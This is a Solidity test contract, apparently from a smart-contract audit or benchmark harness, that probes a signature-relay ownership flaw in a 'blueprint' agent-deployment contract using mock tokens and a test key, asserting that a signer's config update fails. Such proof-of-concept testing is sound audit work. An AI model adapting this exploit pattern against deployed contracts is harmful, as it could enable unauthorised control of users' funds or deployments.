// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_293_L07_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    address signer;
    address relayer = address(0xBEEF);
    address worker = address(0xCAFE);

    function _setup() private {
        signer = vm.addr(PK);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createViaSig() private returns (bytes32 requestID) {
        string memory prop = "base64Proposal";
        string memory url = "https://example.com";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        requestID = blueprint.createAgentWithTokenWithSig(
            projectId, prop, dummyAddress, url, address(mockToken), sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        bytes32 requestID = _createViaSig();

        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        string memory upd = "updatedConfig";
        bytes32 digest2 = blueprint.getRequestDeploymentDigest(projectId, upd, "app.crestal.network");
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(PK, digest2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);

        vm.prank(signer);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken), projectId, requestID, upd, sig2
            )
        );
        assertFalse(ok, "update succeeded - signer was recorded as owner");
    }
}
